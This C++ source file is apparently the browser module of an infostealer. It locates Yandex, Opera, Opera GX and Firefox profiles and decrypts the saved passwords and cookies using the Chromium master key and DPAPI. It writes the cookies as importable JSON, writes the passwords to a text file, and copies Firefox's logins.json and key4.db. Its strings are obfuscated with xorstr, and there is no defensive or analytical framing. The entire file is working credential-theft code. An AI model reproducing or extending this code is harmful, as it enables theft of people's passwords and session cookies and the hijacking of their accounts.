#include "browser/standard_grabber.h"
#include "browser/browser_utils.h"
#include "crypto/crypto_utils.h"
#include "report.h"
#include "sqlite3.h"
#include "xorstr.h"
#include "utils/zc_utils.h"
#include <fstream>
#include <filesystem>

namespace fs = std::filesystem;

void StandardBrowserGrabber::grabAll(const std::string& basePath) {
    std::string appData = zc_utils::getEnvVar("APPDATA");
    std::string localAppData = zc_utils::getEnvVar("LOCALAPPDATA");

    std::string browsersDir = basePath + xorstr("\\Browser");
    if (!fs::exists(browsersDir)) fs::create_directory(browsersDir);

    std::vector<BrowserConfig> browsers = {
        { xorstr("Yandex"), localAppData + xorstr("\\Yandex\\YandexBrowser\\User Data"), xorstr("\\Default") },
        { xorstr("Opera Stable"), appData + xorstr("\\Opera Software\\Opera Stable"), xorstr("") },
        { xorstr("Opera Stable New"), appData + xorstr("\\Opera Software\\Opera Stable"), xorstr("\\Default") },
        { xorstr("Opera GX"), appData + xorstr("\\Opera Software\\Opera GX Stable"), xorstr("") },
        { xorstr("Opera GX New"), appData + xorstr("\\Opera Software\\Opera GX Stable"), xorstr("\\Default") }
    };

    for (const auto& b : browsers) {
        if (fs::exists(b.path)) {
            processBrowser(b, browsersDir);
        }
    }
    processFirefox(browsersDir);
}

void StandardBrowserGrabber::processBrowser(const BrowserConfig& config, const std::string& baseOutputDir) {
    std::string localState = config.path + xorstr("\\Local State");
    std::string dataPath = config.path + config.userDataRaw;

    if (!fs::exists(localState)) return;
    std::vector<BYTE> key = get_master_key_chromium(localState);
    if (key.empty()) return;

    std::string browserDir = baseOutputDir + "\\" + config.name;
    if (browserDir.find(" New") != std::string::npos) {
        browserDir = browserDir.substr(0, browserDir.find(" New"));
    }

    bool dirCreated = false;

    // --- COOKIES ---
    std::vector<std::string> cookiePaths = { dataPath + xorstr("\\Network\\Cookies"), dataPath + xorstr("\\Cookies") };
    for (const auto& cookiesPath : cookiePaths) {
        if (fs::exists(cookiesPath)) {
            std::string tempDb = copy_db_with_wal(cookiesPath);
            if (!tempDb.empty()) {
                sqlite3* db;
                if (sqlite3_open(tempDb.c_str(), &db) == SQLITE_OK) {
                    sqlite3_exec(db, "PRAGMA wal_checkpoint(TRUNCATE);", NULL, NULL, NULL);
                    sqlite3_exec(db, "PRAGMA journal_mode=DELETE;", NULL, NULL, NULL);
                    sqlite3_stmt* stmt;
                    std::string query = xorstr("SELECT host_key, name, encrypted_value, path, is_secure, is_httponly, samesite, expires_utc FROM cookies");
                    if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, NULL) == SQLITE_OK) {
                        std::ofstream f;
                        bool fileOpen = false; bool first = true;

                        int cookieCounter = 0;

                        while (sqlite3_step(stmt) == SQLITE_ROW) {
                            std::string host = (char*)sqlite3_column_text(stmt, 0);
                            std::string name = (char*)sqlite3_column_text(stmt, 1);
                            const void* blob = sqlite3_column_blob(stmt, 2); int len = sqlite3_column_bytes(stmt, 2);
                            std::string path = (char*)sqlite3_column_text(stmt, 3);
                            bool is_secure = sqlite3_column_int(stmt, 4); bool is_httponly = sqlite3_column_int(stmt, 5);
                            int samesite = sqlite3_column_int(stmt, 6); long long expires_micro = sqlite3_column_int64(stmt, 7);

                            std::vector<BYTE> enc((BYTE*)blob, (BYTE*)blob + len);
                            std::string val_raw;
                            if (enc.size() > 3 && enc[0] == 'v' && enc[1] == '1') val_raw = AESGCMDecrypt(enc, key);
                            else {
                                DATA_BLOB in = { (DWORD)enc.size(), (BYTE*)enc.data() }, out;
                                if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
                                    val_raw = std::string((char*)out.pbData, out.cbData); LocalFree(out.pbData);
                                }
                            }
                            std::string val = clean_cookie_value(name, val_raw);
                            if (val.empty()) continue;

                            cookieCounter++;

                            if (!fileOpen) {
                                if (!dirCreated) { fs::create_directory(browserDir); dirCreated = true; }
                                f.open(browserDir + xorstr("\\Cookies.json"), std::ios::app);
                                f.seekp(0, std::ios::end);
                                if (f.tellp() == 0) { f << "[\n"; first = true; }
                                else { f << ",\n"; first = false; }
                                fileOpen = true;
                            }
                            if (!first) f << ",\n"; first = false;

                            long long expires = 0; if (expires_micro != 0) expires = (expires_micro / 1000000) - 11644473600LL; if (expires < 0) expires = 0;
                            std::string ss = "unspecified"; if (samesite == 1) ss = "lax"; if (samesite == 2) ss = "strict";
                            std::string protocol = is_secure ? "https://" : "http://";
                            std::string url_host = (host.size() > 0 && host[0] == '.') ? host.substr(1) : host;

                            f << "  {\n";
                            f << "    \"url\": \"" << protocol << url_host << "\",\n";
                            f << "    \"domain\": \"" << json_escape_std(host) << "\",\n";
                            f << "    \"name\": \"" << json_escape_std(name) << "\",\n";
                            f << "    \"path\": \"" << json_escape_std(path) << "\",\n";
                            f << "    \"value\": \"" << json_escape_std(val) << "\",\n";
                            f << "    \"hostOnly\": " << (host.size() > 0 && host[0] != '.' ? "true" : "false") << ",\n";
                            f << "    \"secure\": " << (is_secure ? "true" : "false") << ",\n";
                            f << "    \"httpOnly\": " << (is_httponly ? "true" : "false") << ",\n";
                            f << "    \"sameSite\": \"" << ss << "\",\n";
                            f << "    \"session\": " << (expires == 0 ? "true" : "false") << ",\n";
                            f << "    \"expirationDate\": " << expires << "\n";
                            f << "  }";
                        }

                        if (cookieCounter > 0) {
                            ReportStats::addCookies(config.name, cookieCounter);
                        }

                        if (fileOpen) { f << "\n]"; f.close(); }
                        sqlite3_finalize(stmt);
                    }
                    sqlite3_close(db);
                }
                std::error_code ec; fs::remove_all(fs::path(tempDb).parent_path(), ec);
                break;
            }
        }
    }

    // --- PASSWORDS ---
    std::vector<std::string> loginPaths = { dataPath + xorstr("\\Login Data"), config.path + xorstr("\\Login Data") };
    for (const auto& lp : loginPaths) {
        if (fs::exists(lp)) {
            std::string tempDb = copy_db_with_wal(lp);
            if (!tempDb.empty()) {
                sqlite3* db;
                if (sqlite3_open(tempDb.c_str(), &db) == SQLITE_OK) {
                    sqlite3_exec(db, "PRAGMA wal_checkpoint(TRUNCATE);", NULL, NULL, NULL);
                    sqlite3_exec(db, "PRAGMA journal_mode=DELETE;", NULL, NULL, NULL);
                    sqlite3_stmt* stmt;
                    std::string query = xorstr("SELECT origin_url, username_value, password_value FROM logins");
                    if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, NULL) == SQLITE_OK) {
                        std::ofstream f; bool fileOpen = false;
                        while (sqlite3_step(stmt) == SQLITE_ROW) {
                            std::string url = (char*)sqlite3_column_text(stmt, 0);
                            std::string user = (char*)sqlite3_column_text(stmt, 1);
                            const void* blob = sqlite3_column_blob(stmt, 2); int len = sqlite3_column_bytes(stmt, 2);
                            std::vector<BYTE> enc((BYTE*)blob, (BYTE*)blob + len);
                            std::string pass;
                            if (enc.size() > 3 && enc[0] == 'v' && enc[1] == '1') pass = AESGCMDecrypt(enc, key);
                            else {
                                DATA_BLOB in = { (DWORD)enc.size(), (BYTE*)enc.data() }, out;
                                if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
                                    pass = std::string((char*)out.pbData, out.cbData); LocalFree(out.pbData);
                                }
                            }
                            if (user.empty() || pass.empty()) continue;
                            if (!fileOpen) {
                                if (!dirCreated) { fs::create_directory(browserDir); dirCreated = true; }
                                f.open(browserDir + xorstr("\\Passwords.txt"), std::ios::app); fileOpen = true;
                            }
                            f << "Url: " << url << "\nUser: " << user << "\nPass: " << pass << "\n================================\n";
                        }
                        if (fileOpen) f.close(); sqlite3_finalize(stmt);
                    }
                    sqlite3_close(db);
                }
                std::error_code ec; fs::remove_all(fs::path(tempDb).parent_path(), ec); break;
            }
        }
    }
}

void StandardBrowserGrabber::processFirefox(const std::string& baseOutputDir) {
    std::string appData = zc_utils::getEnvVar("APPDATA");
    std::string firefoxProfiles = appData + xorstr("\\Mozilla\\Firefox\\Profiles");
    if (!fs::exists(firefoxProfiles)) return;

    std::string browserDir = baseOutputDir + xorstr("\\Firefox");
    bool dirCreated = false;

    for (const auto& entry : fs::directory_iterator(firefoxProfiles)) {
        if (!entry.is_directory()) continue;
        std::string profilePath = entry.path().string();
        std::string profileName = entry.path().filename().string();

        std::string cookiesPath = profilePath + xorstr("\\cookies.sqlite");
        if (fs::exists(cookiesPath)) {
            std::string tempDb = copy_db_with_wal(cookiesPath);
            if (!tempDb.empty()) {
                sqlite3* db;
                if (sqlite3_open(tempDb.c_str(), &db) == SQLITE_OK) {
                    sqlite3_exec(db, "PRAGMA wal_checkpoint(TRUNCATE);", NULL, NULL, NULL);
                    sqlite3_exec(db, "PRAGMA journal_mode=DELETE;", NULL, NULL, NULL);
                    sqlite3_stmt* stmt;
                    std::string query = xorstr("SELECT host, name, value, path, isSecure, isHttpOnly, expiry FROM moz_cookies");
                    if (sqlite3_prepare_v2(db, query.c_str(), -1, &stmt, NULL) == SQLITE_OK) {
                        std::ofstream f; bool fileOpen = false; bool first = true;

                        int ffCookieCounter = 0;

                        while (sqlite3_step(stmt) == SQLITE_ROW) {
                            std::string host = (char*)sqlite3_column_text(stmt, 0);
                            std::string name = (char*)sqlite3_column_text(stmt, 1);
                            std::string val = (char*)sqlite3_column_text(stmt, 2);
                            std::string path = (char*)sqlite3_column_text(stmt, 3);
                            bool is_secure = sqlite3_column_int(stmt, 4); bool is_httponly = sqlite3_column_int(stmt, 5);
                            long long expiry = sqlite3_column_int64(stmt, 6);
                            if (val.empty()) continue;

                            ffCookieCounter++;

                            if (!fileOpen) {
                                if (!dirCreated) { fs::create_directory(browserDir); dirCreated = true; }
                                f.open(browserDir + xorstr("\\Cookies.json")); // Используем простое имя
                                if (f.is_open()) { f << "[\n"; fileOpen = true; }
                                else break;
                            }
                            if (!first) f << ",\n"; first = false;

                            std::string protocol = is_secure ? "https://" : "http://";
                            std::string url_host = (host.size() > 0 && host[0] == '.') ? host.substr(1) : host;
                            f << "  {\n";
                            f << "    \"url\": \"" << protocol << url_host << "\",\n";
                            f << "    \"domain\": \"" << json_escape_std(host) << "\",\n";
                            f << "    \"name\": \"" << json_escape_std(name) << "\",\n";
                            f << "    \"path\": \"" << json_escape_std(path) << "\",\n";
                            f << "    \"value\": \"" << json_escape_std(val) << "\",\n";
                            f << "    \"hostOnly\": " << (host.size() > 0 && host[0] != '.' ? "true" : "false") << ",\n";
                            f << "    \"secure\": " << (is_secure ? "true" : "false") << ",\n";
                            f << "    \"httpOnly\": " << (is_httponly ? "true" : "false") << ",\n";
                            f << "    \"expirationDate\": " << expiry << "\n";
                            f << "  }";
                        }

                        if (ffCookieCounter > 0) {
                            ReportStats::addCookies(xorstr("Firefox"), ffCookieCounter);
                        }

                        if (fileOpen) { f << "\n]"; f.close(); }
                        sqlite3_finalize(stmt);
                    }
                    sqlite3_close(db);
                }
                std::error_code ec; fs::remove_all(fs::path(tempDb).parent_path(), ec);
            }
        }

        std::string loginsSrc = profilePath + xorstr("\\logins.json");
        std::string keySrc = profilePath + xorstr("\\key4.db");
        if (fs::exists(loginsSrc) && fs::exists(keySrc)) {
            if (!dirCreated) { fs::create_directory(browserDir); dirCreated = true; }
            std::string loginsDest = browserDir + xorstr("\\logins_") + profileName + xorstr(".json");
            if (!CopyFileA(loginsSrc.c_str(), loginsDest.c_str(), FALSE)) CopyLockedFile_Std(s2ws_std(loginsSrc), s2ws_std(loginsDest));
            std::string keyDest = browserDir + xorstr("\\key4_") + profileName + xorstr(".db");
            if (!CopyFileA(keySrc.c_str(), keyDest.c_str(), FALSE)) CopyLockedFile_Std(s2ws_std(keySrc), s2ws_std(keyDest));
        }
    }
}
